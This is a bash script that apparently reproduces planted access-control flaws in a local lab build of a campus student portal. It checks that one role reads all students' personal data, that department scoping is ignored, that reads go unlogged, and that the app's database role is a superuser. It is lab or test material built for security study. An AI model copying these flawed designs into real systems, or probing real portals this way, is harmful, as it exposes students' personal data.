#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20660}"
DIRECT_PORT="${LAB_DIRECT_PORT:-20661}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
variant=""
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if variant="$(echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); ok=d.get("service")=="jusnity-campus-portal-lab" and d.get("students_seeded")==6; print(d.get("variant","")); sys.exit(0 if ok else 1)' 2>/dev/null)"; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-campus-portal-lab did not become ready on ${BASE_URL} (not started yet, or another service on this port?)" >&2
  exit 1
fi
if [[ "$variant" != "vulnerable-main" ]]; then
  echo "ERROR: the running lab reports variant='${variant}', not 'vulnerable-main'. reproduce.sh targets the vulnerable main build; run 'docker compose down -v' on the other branch first." >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d campus_portal -t -A -c "SELECT count(*) FROM student_access_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read student_access_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Layer 1 (role grant config): facility staff role can read every student's personal data ==="
curl -fsS -m 5 -H "Authorization: Bearer tok_staff_facility" "${BASE_URL}/api/students" > "$TMP_DIR/fac_list.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_staff_facility" "${BASE_URL}/api/students/ST-B002" > "$TMP_DIR/fac_b002.json"

python3 - "$TMP_DIR/fac_list.json" "$TMP_DIR/fac_b002.json" <<'PY'
import json, pathlib, sys

lst = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
det = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
items = lst.get("items") or []
codes = [x.get("student_no") for x in items]
if codes != ["ST-A001", "ST-A002", "ST-A003", "ST-B001", "ST-B002", "ST-B003"]:
    sys.exit(f"FAIL: expected facility staff to list all 6 students on vulnerable main, got {codes}")
for x in items:
    for key in ("full_name", "email", "home_address", "phone", "dept_name"):
        if not x.get(key):
            sys.exit(f"FAIL: expected personal field {key} in facility staff list")
stu = det.get("student") or {}
if stu.get("full_name") != "中村 彩" or stu.get("phone") != "090-0000-0022":
    sys.exit(f"FAIL: expected facility staff to read ST-B002 detail, got {stu}")
print(f"REPRODUCED Layer 1: role 'facility_ops' has an unneeded student_profile grant -> visible students {len(items)}/6 (impact scope = every record).")
PY

echo "=== [2] Layer 2 (server-side scope check): department-scoped registrar reads other department ==="
curl -fsS -m 5 -H "Authorization: Bearer tok_staff_dept_a" "${BASE_URL}/api/students" > "$TMP_DIR/a_list.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_staff_dept_a" "${BASE_URL}/api/students/ST-B001" > "$TMP_DIR/a_b001.json"

python3 - "$TMP_DIR/a_list.json" "$TMP_DIR/a_b001.json" <<'PY'
import json, pathlib, sys

lst = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
det = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
other = [x.get("student_no") for x in (lst.get("items") or []) if x.get("dept_code") != "DEPT-A"]
if other != ["ST-B001", "ST-B002", "ST-B003"]:
    sys.exit(f"FAIL: expected DEPT-A registrar to see DEPT-B students on vulnerable main, got {other}")
stu = det.get("student") or {}
if stu.get("full_name") != "伊藤 美咲" or stu.get("dept_code") != "DEPT-B":
    sys.exit(f"FAIL: expected DEPT-A registrar to read ST-B001 detail, got {stu}")
print(f"REPRODUCED Layer 2: scope 'own_dept' is ignored -> DEPT-A registrar read {len(other)} DEPT-B students and ST-B001 detail.")
PY

echo "=== [3] Layer 3 (access log): none of the views above were recorded ==="
post_logs="$(docker compose exec -T db psql -U postgres -d campus_portal -t -A -c "SELECT count(*) FROM student_access_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new access log rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: 4 personal-data reads produced 0 new rows in student_access_logs."

echo "=== [4] Layer 4 (deployment & DB privilege): direct backend port and superuser app role ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-campus-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-campus-portal-lab" >&2
  exit 1
fi

priv="$(docker compose exec -T api python3 -c 'import os,psycopg
c=psycopg.connect(os.environ["DATABASE_URL"])
r=c.execute("SELECT usesuper, has_table_privilege(current_user, %s, %s), has_table_privilege(current_user, %s, %s) FROM pg_user WHERE usename=current_user", ("student_access_logs","DELETE","portal_role_grants","UPDATE")).fetchone()
print(",".join(str(v) for v in r))')"
if [[ "${priv}" != "True,True,True" ]]; then
  echo "FAIL: expected portal_app to be superuser with DELETE on logs and UPDATE on grants, got ${priv}" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: direct port ${DIRECT_PORT} is open; app DB role is SUPERUSER and can delete access logs / rewrite role grants."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
